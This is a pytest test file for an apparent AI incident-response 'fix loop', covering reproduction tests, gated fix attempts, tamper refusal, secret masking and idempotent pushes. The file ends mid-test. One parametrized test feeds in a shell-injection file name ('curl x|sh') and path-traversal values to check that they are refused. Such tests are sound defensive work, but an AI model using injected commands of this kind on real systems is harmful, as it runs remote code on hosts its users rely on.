"""T10 fix loop tests (FR-01, FR-10, FR-11, NFR-02, NFR-18, NFR-24). Offline: FakeModel, a real throwaway git repo and real
sandbox branches/worktrees; only the Docker parts (confirm-fails run and the three gates) and the push are faked."""
import json
import os
import re
import subprocess
import sys
import threading
import time
from collections import defaultdict, deque
from pathlib import Path

import psycopg
import pytest
from psycopg.rows import dict_row

from aisre import api
from aisre.adapters.core import Refused
from aisre.adapters.github import push_command
from aisre.db import init_schema
import aisre.sandbox as sandbox
from aisre.lifecycle import fix
from aisre.model import FakeModel, LoginRequired, Paused, Step
from aisre.worker import Ctx, Worker

ADMIN_URL = "postgresql://aisre:aisre@localhost:5432/aisre"
TEST_URL = "postgresql://aisre:aisre@localhost:5432/aisre_test_fix_loop"  # DATABASE_URL is ignored on purpose
SECRET = "Authorization: Bearer abcdef0123456789abcdef0123456789"
TOKEN = "abcdef0123456789abcdef0123456789"

APP = "def total(items):\n    return sum(i['price'] * i['qty'] for i in items)\n"
APP_FIXED = "def total(items):\n    return sum(i['price'] * i.get('qty', 1) for i in items)\n"
EXISTING_TEST = "from app import total\n\n\ndef test_total():\n    assert total([{'price': 2, 'qty': 3}]) == 6\n"
REPRO = "from app import total\n\n\ndef test_missing_qty():\n    assert total([{'price': 2}]) == 2\n"
REPRO_PASSES = "def test_nothing():\n    assert True\n"


def git(cwd, *a):
    p = subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", *a], cwd=cwd, capture_output=True, text=True)
    assert p.returncode == 0, p.stderr
    return p.stdout.strip()


@pytest.fixture(scope="session")
def dsn():
    with psycopg.connect(ADMIN_URL, autocommit=True) as admin:
        if not admin.execute("SELECT 1 FROM pg_database WHERE datname='aisre_test_fix_loop'").fetchone():
            admin.execute("CREATE DATABASE aisre_test_fix_loop")
    return TEST_URL


@pytest.fixture
def db(dsn):
    with psycopg.connect(dsn, autocommit=True) as c:
        c.execute("DROP SCHEMA IF EXISTS public CASCADE")
        c.execute("CREATE SCHEMA public")
        init_schema(c)
        yield c


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "clone"
    (r / "tests").mkdir(parents=True)
    (r / "app.py").write_text(APP)
    (r / "tests" / "test_app.py").write_text(EXISTING_TEST)
    (r / "requirements.txt").write_text("")
    git(r, "init", "-q", "-b", "main")
    git(r, "add", "-A")
    git(r, "commit", "-q", "-m", "base")
    return r


def hid_of(path):
    return int(re.search(r"-h(\d+)", str(path)).group(1))


class Model:
    """FakeModel per hypothesis (routed by the worktree path), so parallel tests cannot steal each other's steps.
    A step is (text, writes: {relpath: content}, tool_uses) or an exception; writes stand in for the model's Edit/Write."""

    def __init__(self, events, scripts, delay=0):
        self.events, self.delay = events, delay
        self.fakes = {h: FakeModel([s if isinstance(s, BaseException) else Step(s[0], 100, s[2] if len(s) > 2 else [])
                                    for s in steps]) for h, steps in scripts.items()}
        self.writes = {h: deque(None if isinstance(s, BaseException) else s[1] for s in steps) for h, steps in scripts.items()}
        self.lock, self.live, self.peak = threading.Lock(), 0, 0

    @property
    def calls(self):
        return [c for f in self.fakes.values() for c in f.calls]

    def run(self, prompt, *, policy, cwd, **kw):
        h = hid_of(cwd)
        self.events.append(("model", policy, h))
        with self.lock:
            self.live += 1
            self.peak = max(self.peak, self.live)
        try:
            time.sleep(self.delay)
            for rel, content in (self.writes[h].popleft() or {}).items():
                Path(cwd, rel).parent.mkdir(parents=True, exist_ok=True)
                Path(cwd, rel).write_text(content)
            return self.fakes[h].run(prompt, policy=policy, cwd=cwd, **kw)
        finally:
            with self.lock:
                self.live -= 1


def reproduce_step(path="tests/test_repro.py", content=REPRO):
    return (json.dumps({"test_path": path}), {path: content})


def fix_step(content=APP_FIXED, extra=None, tools=()):
    return (json.dumps({"summary": "default qty to 1"}), {"app.py": content, **(extra or {})}, list(tools))


class Rig:
    def __init__(self, dsn, db, repo, tmp_path, scripts, gate_script=None, delay=0):
        self.dsn, self.db, self.repo, self.tmp = dsn, db, repo, tmp_path
        self.events, self.pushes = [], []
        self.base = git(repo, "rev-parse", "HEAD")
        self.gate_script = defaultdict(deque, {h: deque(v) for h, v in (gate_script or {}).items()})
        self.gate_calls = []
        self.on_gates, self.push_crash = None, False
        self.model = Model(self.events, scripts, delay)
        self.handlers = self.make()

    def make(self, model=None):
        self.model = model or self.model
        self.fixer = fix.make_fixer(backend=self.model, connect=lambda: psycopg.connect(self.dsn, autocommit=True),
                                 gates=self.gates, confirm_fails=self.confirm, push=self.push, repo=self.repo,
                                 base=self.base, workdir=self.tmp / "work")
        return self.fixer.handlers

    def confirm(self, sb, path):
        """Stand-in for the container: really run the new test against the base code."""
        self.events.append(("confirm", hid_of(sb.wt)))
        p = subprocess.run([sys.executable, "-m", "pytest", "-q", "-p", "no:cacheprovider", path], cwd=sb.wt,
                           capture_output=True, text=True, env={**os.environ, "PYTHONDONTWRITEBYTECODE": "1"})
        return p.returncode == 1 and "1 failed" in p.stdout, p.stdout

    def gates(self, sb, sha, import_module=None):
        """Real tamper check, scripted gate results (None = all pass, or the name of the gate that fails)."""
        h = hid_of(sb.wt)
        self.events.append(("gates", h))
        self.gate_calls.append((h, sha))
        nxt = self.gate_script[h].popleft() if self.gate_script[h] else None
        if self.on_gates:
            self.on_gates()
        if isinstance(nxt, BaseException):
            raise nxt
        tamper = sandbox.check_tamper(sb, sha)
        out = f"pytest output {SECRET}"
        gates = {k: {"passed": nxt != k and not tamper, "output": out, "timed_out": False, "exit_code": 0}
                 for k in ("repro_flips", "existing_suite", "build")}
        return {"commit": sha, "tamper": tamper, "gates": gates, "passed": not tamper and nxt is None}

    def push(self, repo_dir, branch, incident_id):
        assert branch.startswith("fix/")
        self.pushes.append((branch, git(self.repo, "rev-parse", f"refs/heads/{branch}")))
        if self.push_crash:
            self.push_crash = False
            raise RuntimeError("crash after push, before the marker")

    def incident(self, hyps=1, secret_in_evidence=False):
        with psycopg.connect(self.dsn, autocommit=True, row_factory=dict_row) as c:
            iid = api.create_incident(c, "checkout returns 500")
        self.db.execute("UPDATE incident SET state='Fixing', verified_priority='P2' WHERE id=%s", (iid,))
        ev = self.db.execute("INSERT INTO evidence_item (incident_id, source, link, body) VALUES (%s,'render_logs','http://l',%s) "
                             "RETURNING id", (iid, "KeyError: 'qty'\n" + (SECRET if secret_in_evidence else ""))).fetchone()[0]
        self.iid, self.ev, self.hids = iid, ev, []
        for rank in range(1, hyps + 1):
            self.hids.append(self.db.execute(
                "INSERT INTO hypothesis (incident_id, statement, supporting, rank, test_plan) VALUES (%s,%s,%s,%s,'call total') "
                "RETURNING id", (iid, f"missing qty -> KeyError (variant {rank})", [ev], rank)).fetchone()[0])
        return iid

    def worker(self, wid="w1"):
        return Worker(lambda: psycopg.connect(self.dsn, autocommit=True), self.handlers, worker_id=wid, sleep=lambda s: None)

    def val(self, sql, *a):
        return self.db.execute(sql, a).fetchone()[0]

    def branches(self):
        return git(self.repo, "for-each-ref", "--format=%(refname:short)", "refs/heads/fix/").split()

    def stage(self, name, rnd=1):
        """Run one handler the way the worker does, including its checkpoint write."""
        ctx = Ctx(self.db, 1, self.iid, rnd, name, "w1")
        res = self.handlers[name](ctx) or {}
        self.db.execute("INSERT INTO checkpoint (incident_id, stage, round, result) VALUES (%s,%s,%s,%s) ON CONFLICT DO NOTHING",
                        (self.iid, name, rnd, json.dumps(res)))
        return res


@pytest.fixture
def rig(dsn, db, repo, tmp_path):
    def make(scripts, **kw):
        return Rig(dsn, db, repo, tmp_path, scripts, **kw)
    return make


def attempts(r, hid):
    return r.db.execute("SELECT attempt_number, commit_sha, gate_results, outcome_reason FROM attempt a JOIN hypothesis_test t "
                        "ON t.id=a.test_id WHERE t.hypothesis_id=%s ORDER BY t.id, attempt_number", (hid,)).fetchall()


# ---------------------------------------------------------------------------------------------------------------
def test_handlers_exposed():
    assert set(fix.HANDLERS) == {"reproduce", "write fix", "test", "rework"}


def test_retry_then_pass(rig):
    """FR-10, FR-11, scenario retry-then-pass: attempt 1 fails gate 1, attempt 2 passes, checkpoint 2 is reached."""
    r = rig({1: [reproduce_step(), fix_step("def total(items):\n    return 0\n"), fix_step()]}, gate_script={1: ["repro_flips"]})
    iid = r.incident()
    assert r.worker().step() == "worked"
    h = r.hids[0]
    # a failing test is written and confirmed failing before any fix is written (FR-10)
    assert r.events[:3] == [("model", "reproduce", h), ("confirm", h), ("model", "fix", h)]
    assert [e[0] for e in r.events] == ["model", "confirm", "model", "gates", "model", "gates"]
    rows = attempts(r, h)
    assert [x[0] for x in rows] == [1, 2]
    assert rows[0][2]["passed"] is False and "repro_flips" in rows[0][3]
    assert rows[1][2]["passed"] is True
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "AwaitingApproval"
    assert r.val("SELECT status FROM hypothesis WHERE id=%s", h) == "confirmed"
    # three gates, same commit: gated commit == recorded commit == branch tip == pushed commit
    res = r.val("SELECT result FROM checkpoint WHERE incident_id=%s AND stage='test'", iid)
    branch = f"fix/incident-{iid}-h{h}"
    tip = git(r.repo, "rev-parse", f"refs/heads/{branch}")
    assert res["commit"] == tip == rows[1][1] == r.gate_calls[-1][1] and r.pushes == [(branch, tip)]
    assert set(res["gates"]["gates"]) == {"repro_flips", "existing_suite", "build"} and res["gates"]["passed"]
    assert res["branch"] == branch and res["evidence"] == [r.ev] and "get('qty', 1)" in res["diff"]
    assert r.branches() == [branch]


def test_every_change_links_to_hypothesis_and_evidence(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    r.incident()
    r.worker().step()
    h = r.hids[0]
    for sha in git(r.repo, "rev-list", f"{r.base}..fix/incident-{r.iid}-h{h}").split():
        msg = git(r.repo, "log", "-1", "--format=%B", sha)
        assert f"Hypothesis: {h}" in msg and f"Evidence: {r.ev}" in msg
    assert git(r.repo, "diff", "--name-only", r.base, f"fix/incident-{r.iid}-h{h}").split() == ["app.py", "tests/test_repro.py"]
    assert r.val("SELECT diff FROM attempt LIMIT 1").count("qty") >= 1  # the diff is stored per attempt


def test_non_python_change_fails_the_attempt(rig):
    r = rig({1: [reproduce_step(), fix_step(extra={"config.yml": "x: 1\n"}), fix_step()]})
    r.incident()
    r.worker().step()
    rows = attempts(r, r.hids[0])
    assert "non-Python" in rows[0][3] and rows[0][1] is None and rows[1][2]["passed"]


def test_three_failed_attempts_refute_and_end_inconclusive(rig):
    """FR-11: a failed gate is one attempt, at most 3, then refuted; FR-09/decision: Inconclusive, no Fix branch."""
    bad = fix_step("def total(items):\n    return 0\n")
    r = rig({1: [reproduce_step(), bad, bad, bad]}, gate_script={1: ["repro_flips", "existing_suite", "build"]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    assert [x[0] for x in attempts(r, h)] == [1, 2, 3]
    assert [e for e in r.events if e[:2] == ("model", "fix")].__len__() == 3
    assert r.val("SELECT status FROM hypothesis WHERE id=%s", h) == "refuted"
    assert "3 attempts" in r.val("SELECT status_reason FROM hypothesis WHERE id=%s", h)
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"
    assert r.val("SELECT count(*) FROM notification WHERE incident_id=%s AND kind='inconclusive'", iid) == 1
    assert r.pushes == [] and r.branches() == []
    assert r.val("SELECT count(*) FROM checkpoint WHERE incident_id=%s AND stage='test'", iid) == 0


def test_no_testable_hypothesis_is_inconclusive_without_branch(rig):
    r = rig({})
    iid = r.incident(hyps=0)
    r.worker().step()
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"
    assert r.events == [] and r.pushes == [] and r.branches() == []
    assert r.val("SELECT count(*) FROM notification WHERE incident_id=%s AND kind='inconclusive'", iid) == 1


def test_reproduction_that_does_not_fail_refutes_without_a_fix(rig):
    r = rig({1: [reproduce_step("tests/test_nothing.py", REPRO_PASSES)]})
    iid = r.incident()
    r.worker().step()
    assert r.val("SELECT status FROM hypothesis WHERE id=%s", r.hids[0]) == "refuted"
    assert "did not fail" in r.val("SELECT status_reason FROM hypothesis WHERE id=%s", r.hids[0])
    assert ("model", "fix", r.hids[0]) not in r.events
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive" and r.branches() == []


def test_reproduction_must_not_touch_other_files(rig):
    r = rig({1: [("{\"test_path\": \"tests/test_repro.py\"}", {"tests/test_repro.py": REPRO, "app.py": APP_FIXED})]})
    r.incident()
    r.worker().step()
    assert "other than the new test" in r.val("SELECT status_reason FROM hypothesis WHERE id=%s", r.hids[0])
    assert ("confirm", r.hids[0]) not in r.events


def test_tamper_is_refused_and_commits_stay_on_fix_branches(rig):
    """NFR-24, AC-22: the pre-tool check refuses existing/locked tests; a commit that edits one fails its gates."""
    existing = {"tests/test_app.py": EXISTING_TEST.replace("== 6", "== 7")}
    tools = [("Edit", {"file_path": "tests/test_app.py"}), ("Edit", {"file_path": "tests/test_repro.py"}),
             ("Edit", {"file_path": "../outside.py"})]
    r = rig({1: [reproduce_step(), fix_step(extra=existing, tools=tools), fix_step()]})
    iid = r.incident()
    main = git(r.repo, "rev-parse", "main")
    r.worker().step()
    h = r.hids[0]
    log = r.model.fakes[h].tool_log
    assert [ok for _, _, ok, _ in log] == [False, False, False]
    rows = attempts(r, h)
    assert "tamper" in rows[0][3] and "tests/test_app.py" in rows[0][3] and rows[0][2]["passed"] is False
    assert rows[1][2]["passed"] is True
    assert git(r.repo, "rev-parse", "main") == main and r.branches() == [f"fix/incident-{iid}-h{h}"]
    assert git(r.repo, "show", f"fix/incident-{iid}-h{h}:tests/test_app.py") == EXISTING_TEST.strip()
    with pytest.raises(Refused):
        push_command("main", "hooks")
    with pytest.raises(ValueError):
        sandbox.create(r.repo, r.base, "main-2", root=r.tmp / "x")


def test_at_most_two_hypotheses_tested_in_parallel(rig):
    """NFR-18: of 4 hypotheses only the top 2 get a test, and they run side by side; one Fix branch is pushed."""
    scripts = {h: [reproduce_step(), fix_step()] for h in (1, 2)}
    r = rig(scripts, delay=0.3)
    r.hids = None
    iid = r.incident(hyps=4)
    # ids are 1..4 on a fresh schema; scripts are keyed by them
    r.worker().step()
    assert r.model.peak == 2
    assert r.val("SELECT count(*) FROM hypothesis_test WHERE incident_id=%s", iid) == 2
    assert {e[2] for e in r.events if e[0] == "model"} == {1, 2}
    assert r.branches() == [f"fix/incident-{iid}-h1"]  # best-ranked passing hypothesis only
    assert [p[0] for p in r.pushes] == [f"fix/incident-{iid}-h1"]
    assert r.val("SELECT status FROM hypothesis WHERE id=3") == "proposed"


def test_run_parallel_cap_and_fix_uses_it(rig, monkeypatch):
    live, peak, lock = [0], [0], threading.Lock()

    def task():
        with lock:
            live[0] += 1
            peak[0] = max(peak[0], live[0])
        time.sleep(0.05)
        with lock:
            live[0] -= 1
    fix.run_parallel([task] * 6, cap=fix.TEST_CAP)
    assert peak[0] == 2
    caps = []
    real = fix.run_parallel
    monkeypatch.setattr(fix, "run_parallel", lambda tasks, cap=None: caps.append(cap) or real(tasks, cap=cap))
    r = rig({1: [reproduce_step(), fix_step()]})
    r.incident()
    r.worker().step()
    assert caps == [2, 2]  # reproduce and write fix both run with the NFR-18 cap


def test_rework_on_request_changes_after_restart(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    branch = f"fix/incident-{iid}-h{h}"
    first = git(r.repo, "rev-parse", branch)
    r.db.execute("INSERT INTO decision (incident_id, checkpoint, choice, person, reason) VALUES (%s,2,'request changes','eng',"
                 "'also handle qty=None')", (iid,))
    r.db.execute("UPDATE incident SET state='Fixing' WHERE id=%s", (iid,))
    r.db.execute("INSERT INTO job (incident_id) VALUES (%s)", (iid,))
    better = "def total(items):\n    return sum(i['price'] * (i.get('qty') or 1) for i in items)\n"
    # a fresh handler set = a worker restart: the Sandbox is rebuilt from git, the branch name stays the same
    r.handlers = r.make(Model(r.events, {h: [fix_step(better)]}))
    r.worker("w2").step()
    stages = [s for (s,) in r.db.execute("SELECT stage FROM checkpoint WHERE incident_id=%s AND round=2 ORDER BY id", (iid,))]
    assert stages == ["rework", "test"]
    assert "also handle qty=None" in r.model.calls[0]["prompt"]
    second = git(r.repo, "rev-parse", branch)
    assert second != first and git(r.repo, "merge-base", "--is-ancestor", first, second) == ""
    assert [p[0] for p in r.pushes] == [branch, branch] and r.branches() == [branch]
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "AwaitingApproval"
    assert r.val("SELECT count(*) FROM hypothesis_test WHERE hypothesis_id=%s", h) == 2
    assert git(r.repo, "show", f"{branch}:app.py") == better.strip()


def test_rework_exhausted_ends_inconclusive(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    first = git(r.repo, "rev-parse", f"fix/incident-{iid}-h{h}")
    r.db.execute("INSERT INTO decision (incident_id, checkpoint, choice, person, reason) VALUES (%s,2,'request changes','eng','no')", (iid,))
    r.db.execute("UPDATE incident SET state='Fixing' WHERE id=%s", (iid,))
    r.db.execute("INSERT INTO job (incident_id) VALUES (%s)", (iid,))
    bad = fix_step("def total(items):\n    return 0\n")
    r.model.fakes[h] = FakeModel([Step(bad[0])] * 3)
    r.model.writes[h] = deque([bad[1]] * 3)
    r.gate_script[h] = deque(["build"] * 3)
    r.worker("w2").step()
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"
    assert git(r.repo, "rev-parse", f"fix/incident-{iid}-h{h}") == first and len(r.pushes) == 1


def test_rerun_is_idempotent(rig):
    """NFR-02: re-running stages (crash, outage) never adds a branch, attempt row or push."""
    r = rig({1: [reproduce_step(), fix_step("def total(items):\n    return 0\n"), fix_step()]},
            gate_script={1: ["build", RuntimeError("crash mid-attempt-2")]})
    iid = r.incident()
    h = r.hids[0]
    first = r.stage("reproduce")
    assert [t["hypothesis_id"] for t in first["tests"]] == [h]
    # reproduce again before its checkpoint was saved, on a restarted worker: same branch, same single test row
    r.db.execute("DELETE FROM checkpoint WHERE incident_id=%s", (iid,))
    r.handlers = r.make(Model(r.events, {h: [reproduce_step(), fix_step()]}))
    r.stage("reproduce")
    assert r.branches() == [f"fix/incident-{iid}-h{h}"]
    assert r.val("SELECT count(*) FROM hypothesis_test WHERE incident_id=%s", iid) == 1
    # write fix crashes in attempt 2 (gates raise), then re-runs: continues at attempt 2, no duplicate rows
    r.handlers = r.make(Model(r.events, {h: [fix_step("def total(items):\n    return 0\n"), fix_step(), fix_step()]}))
    with pytest.raises(RuntimeError):
        r.stage("write fix")
    assert [x[0] for x in attempts(r, h)] == [1]
    r.stage("write fix")
    assert [x[0] for x in attempts(r, h)] == [1, 2]
    calls = len(r.events)
    r.db.execute("DELETE FROM checkpoint WHERE stage='write fix'")
    r.db.execute("UPDATE hypothesis SET status='testing' WHERE id=%s", (h,))
    r.stage("write fix")  # recorded pass: no model call, no gate run, no new row
    assert len(r.events) == calls and [x[0] for x in attempts(r, h)] == [1, 2]
    assert r.val("SELECT status FROM hypothesis WHERE id=%s", h) == "confirmed"  # the early return re-asserts it
    assert r.val("SELECT count(*) FROM timeline_entry WHERE action='reproduction confirmed'") == 1
    r.stage("test")
    r.db.execute("DELETE FROM checkpoint WHERE stage='test'")
    r.stage("test")
    assert len(r.pushes) == 1 and r.branches() == [f"fix/incident-{iid}-h{h}"]


def test_paused_propagates_and_writes_nothing(rig):
    r = rig({1: [reproduce_step(), LoginRequired("expired")]})
    iid = r.incident()
    r.worker().step()  # worker requeues the job; the stage's checkpoint is not written
    h = r.hids[0]
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Paused"
    assert r.val("SELECT status FROM job WHERE incident_id=%s", iid) == "queued"
    assert r.val("SELECT count(*) FROM checkpoint WHERE incident_id=%s AND stage='write fix'", iid) == 0
    assert r.val("SELECT count(*) FROM attempt") == 0 and r.pushes == []
    # direct: Paused escapes the handler with no hypothesis_test row and no status change
    r2 = rig({1: [LoginRequired("expired")]})
    r2.db.execute("DROP SCHEMA public CASCADE")
    r2.db.execute("CREATE SCHEMA public")
    init_schema(r2.db)
    r2.incident()
    with pytest.raises(Paused):
        r2.handlers["reproduce"](Ctx(r2.db, 1, r2.iid, 1, "reproduce", "w1"))
    assert r2.val("SELECT count(*) FROM hypothesis_test") == 0
    assert r2.val("SELECT status FROM hypothesis WHERE id=%s", r2.hids[0]) == "proposed"


def test_masking(rig):
    r = rig({1: [reproduce_step(), fix_step(extra={"leak.py": f"X = '{SECRET}'\n"}), fix_step()]},
            gate_script={1: ["build"]})
    iid = r.incident(secret_in_evidence=True)
    r.worker().step()
    prompts = " ".join(c["prompt"] for c in r.model.calls)
    assert TOKEN not in prompts and "KeyError" in prompts  # masked before the model sees it
    tables = [("attempt", "diff, test_output, outcome_reason, gate_results::text"), ("hypothesis", "statement, status_reason"),
              ("checkpoint", "result::text"), ("timeline_entry", "coalesce(output_summary,''), coalesce(input_summary,'')")]
    for t, cols in tables:
        for row in r.db.execute(f"SELECT {cols} FROM {t}").fetchall():
            assert TOKEN not in " ".join(str(c) for c in row), t
    assert r.val("SELECT count(*) FROM attempt WHERE test_output LIKE %s", "%pytest output%") >= 1


def test_release_after_winner_and_after_restart(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    branch = f"fix/incident-{iid}-h{r.hids[0]}"
    wt = r.tmp / "work" / branch.replace("/", "_") / "wt"
    assert wt.exists()
    r.fixer.release(r.db, iid, keep_branch=True)
    assert not wt.exists() and r.branches() == [branch]  # Sandbox gone, Fix branch kept
    # restart: a fresh Fixer (empty registry) rebuilds the Sandbox from the stored branch and deletes the branch too
    r2 = fix.make_fixer(backend=r.model, connect=lambda: psycopg.connect(r.dsn, autocommit=True), gates=r.gates,
                        confirm_fails=r.confirm, push=r.push, repo=r.repo, base=r.base, workdir=r.tmp / "work")
    r.fixer.sandboxes.clear()
    r2.release(r.db, iid, keep_branch=False)
    assert r.branches() == []


def test_release_with_live_worktree_but_no_registry_entry(rig):
    r3 = rig({1: [reproduce_step(), fix_step()]})
    iid3 = r3.incident()
    r3.worker().step()
    wt3 = r3.tmp / "work" / f"fix_incident-{iid3}-h{r3.hids[0]}" / "wt"
    assert wt3.exists()
    fix.make_fixer(repo=r3.repo, base=r3.base, workdir=r3.tmp / "work").release(r3.db, iid3, keep_branch=False)
    assert not wt3.exists() and r3.branches() == []


def test_rework_exhausted_releases_sandbox(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    wt = r.tmp / "work" / f"fix_incident-{iid}-h{h}" / "wt"
    r.db.execute("INSERT INTO decision (incident_id, checkpoint, choice, person, reason) VALUES (%s,2,'request changes','eng','no')", (iid,))
    r.db.execute("UPDATE incident SET state='Fixing' WHERE id=%s", (iid,))
    r.db.execute("INSERT INTO job (incident_id) VALUES (%s)", (iid,))
    bad = fix_step("def total(items):\n    return 0\n")
    r.model.fakes[h] = FakeModel([Step(bad[0])] * 3)
    r.model.writes[h] = deque([bad[1]] * 3)
    r.gate_script[h] = deque(["build"] * 3)
    r.worker("w2").step()
    assert not wt.exists() and r.branches() == [f"fix/incident-{iid}-h{h}"]


@pytest.mark.parametrize("bad", ["tests/a;curl x|sh;.py", "tests/../x.py", "app.py", "/etc/x.py", "tests/a b.py", "tests/x.py\n"])
def test_unsafe_test_path_is_refused(rig, bad):
    r = rig({1: [("{\"test_path\": %s}" % json.dumps(bad), {"tests/test_repro.py": REPRO})]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    assert "invalid test path" in r.val("SELECT status_reason FROM hypothesis WHERE id=%s", h)
    assert ("confirm", h) not in r.events and r.pushes == [] and r.branches() == []
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"


def test_attempt_diff_is_base_to_commit_and_reproduce_hint_is_quoted(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    d = r.val("SELECT diff FROM attempt")
    assert "tests/test_repro.py" in d and "app.py" in d  # the reproduction test is part of the reviewed change
    res = r.val("SELECT result FROM checkpoint WHERE incident_id=%s AND stage='test'", iid)
    assert res["reproduce"] == f"git checkout fix/incident-{iid}-h{r.hids[0]} && python -m pytest tests/test_repro.py"


def test_oversized_diff_fails_the_attempt(rig, monkeypatch):
    monkeypatch.setattr(fix, "DIFF_CAP", 50)
    big = fix_step()
    r = rig({1: [reproduce_step(), big, big, big]})
    iid = r.incident()
    r.worker().step()
    rows = attempts(r, r.hids[0])
    assert [x[3] for x in rows] == ["diff too large to review"] * 3
    assert r.gate_calls == [] and r.val("SELECT count(*) FROM attempt WHERE diff <> ''") == 0
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"


def test_rework_diff_is_base_to_commit(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.worker().step()
    h = r.hids[0]
    r.db.execute("INSERT INTO decision (incident_id, checkpoint, choice, person, reason) VALUES (%s,2,'request changes','eng','x')", (iid,))
    r.db.execute("UPDATE incident SET state='Fixing' WHERE id=%s", (iid,))
    r.db.execute("INSERT INTO job (incident_id) VALUES (%s)", (iid,))
    r.handlers = r.make(Model(r.events, {h: [fix_step("def total(items):\n    return sum(i['price'] for i in items)\n")]}))
    r.worker("w2").step()
    d = r.val("SELECT diff FROM attempt a JOIN hypothesis_test t ON t.id=a.test_id WHERE t.hypothesis_id=%s ORDER BY t.id DESC LIMIT 1", h)
    assert "tests/test_repro.py" in d


def test_cancel_mid_loop_stops_attempts_and_push(rig):
    r = rig({1: [reproduce_step(), fix_step("def total(items):\n    return 0\n"), fix_step()]}, gate_script={1: ["build"]})
    iid = r.incident()
    r.on_gates = lambda: r.db.execute("UPDATE incident SET state='Cancelled' WHERE id=%s", (iid,))
    r.worker().step()
    assert [x[0] for x in attempts(r, r.hids[0])] == [1]
    assert [e for e in r.events if e[:2] == ("model", "fix")].__len__() == 1
    assert r.pushes == [] and r.val("SELECT state FROM incident WHERE id=%s", iid) == "Cancelled"
    assert r.val("SELECT status FROM hypothesis WHERE id=%s", r.hids[0]) == "testing"  # not refuted by a cancel
    assert r.val("SELECT count(*) FROM checkpoint WHERE incident_id=%s AND stage='test'", iid) == 0


def test_cancel_before_push_pushes_nothing(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    r.stage("reproduce")
    r.stage("write fix")
    r.db.execute("UPDATE incident SET state='Cancelled' WHERE id=%s", (iid,))
    r.stage("test")
    assert r.pushes == []


def test_test_stage_refuses_when_tip_differs_from_gated_commit(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    h = r.hids[0]
    r.stage("reproduce")
    r.stage("write fix")
    git(r.repo, "update-ref", f"refs/heads/fix/incident-{iid}-h{h}", r.base)  # someone moved the branch
    with pytest.raises(RuntimeError, match="not the gated commit"):
        r.handlers["test"](Ctx(r.db, 1, iid, 1, "test", "w1"))
    assert r.pushes == []


def test_crash_between_push_and_marker_repushes_same_commit_once_more(rig):
    r = rig({1: [reproduce_step(), fix_step()]})
    iid = r.incident()
    h = r.hids[0]
    r.stage("reproduce")
    r.stage("write fix")
    r.push_crash = True
    with pytest.raises(RuntimeError, match="crash after push"):
        r.stage("test")
    r.stage("test")
    assert len(r.pushes) == 2 and r.pushes[0] == r.pushes[1]  # same ref, same commit: a no-op remotely
    assert r.branches() == [f"fix/incident-{iid}-h{h}"]
    assert r.val("SELECT count(*) FROM timeline_entry WHERE action='fix branch pushed'") == 1
    r.db.execute("DELETE FROM checkpoint WHERE stage='test'")
    r.stage("test")
    assert len(r.pushes) == 2  # the marker now stops any further push


def test_paused_with_two_hypotheses_in_parallel(rig):
    r = rig({1: [LoginRequired("expired")], 2: [LoginRequired("expired")]})
    iid = r.incident(hyps=2)
    with pytest.raises(Paused):
        r.handlers["reproduce"](Ctx(r.db, 1, iid, 1, "reproduce", "w1"))
    assert r.val("SELECT count(*) FROM hypothesis_test") == 0
    assert r.val("SELECT count(*) FROM hypothesis WHERE status<>'proposed'") == 0
    assert r.val("SELECT count(*) FROM attempt") == 0 and r.pushes == []


def test_config_is_validated_up_front(db, monkeypatch):
    for k in ("AISRE_REPO_CLONE", "AISRE_BASE_COMMIT", "AISRE_GITHUB_REPO", "AISRE_IMPORT_MODULE"):
        monkeypatch.delenv(k, raising=False)
    with pytest.raises(RuntimeError) as e:
        fix.make_handlers()["reproduce"](Ctx(db, 1, 1, 1, "reproduce", "w1"))
    for k in ("AISRE_REPO_CLONE", "AISRE_BASE_COMMIT", "AISRE_GITHUB_REPO", "AISRE_IMPORT_MODULE"):
        assert k in str(e.value)


TWO_FAIL = ("from app import total\n\n\ndef test_a():\n    assert total([{'price': 2}]) == 2\n\n\n"
            "def test_b():\n    assert total([{'price': 3}]) == 3\n")


def test_reproduction_with_two_failing_tests_is_refuted_at_confirm(rig):
    r = rig({1: [reproduce_step("tests/test_two.py", TWO_FAIL)]})
    iid = r.incident()
    r.worker().step()
    assert "did not fail cleanly" in r.val("SELECT status_reason FROM hypothesis WHERE id=%s", r.hids[0])
    assert ("model", "fix", r.hids[0]) not in r.events and r.val("SELECT count(*) FROM attempt") == 0
    assert r.val("SELECT state FROM incident WHERE id=%s", iid) == "Inconclusive"


@pytest.mark.parametrize("counts,ok", [({"failed": 1}, True), ({"failed": 2}, False), ({"failed": 1, "passed": 1}, False),
                                       ({"failed": 1, "errors": 1}, False), (None, False)])
def test_default_confirm_fails_requires_exactly_one_failure(monkeypatch, counts, ok):
    monkeypatch.setattr(fix, "_image", lambda sb: "img")
    monkeypatch.setattr(fix, "_run", lambda *a, **k: {"exit_code": 1, "output": "x", "full": ""})
    monkeypatch.setattr(fix, "_pytest", lambda r, n: counts)
    sb = type("S", (), {"wt": "."})()
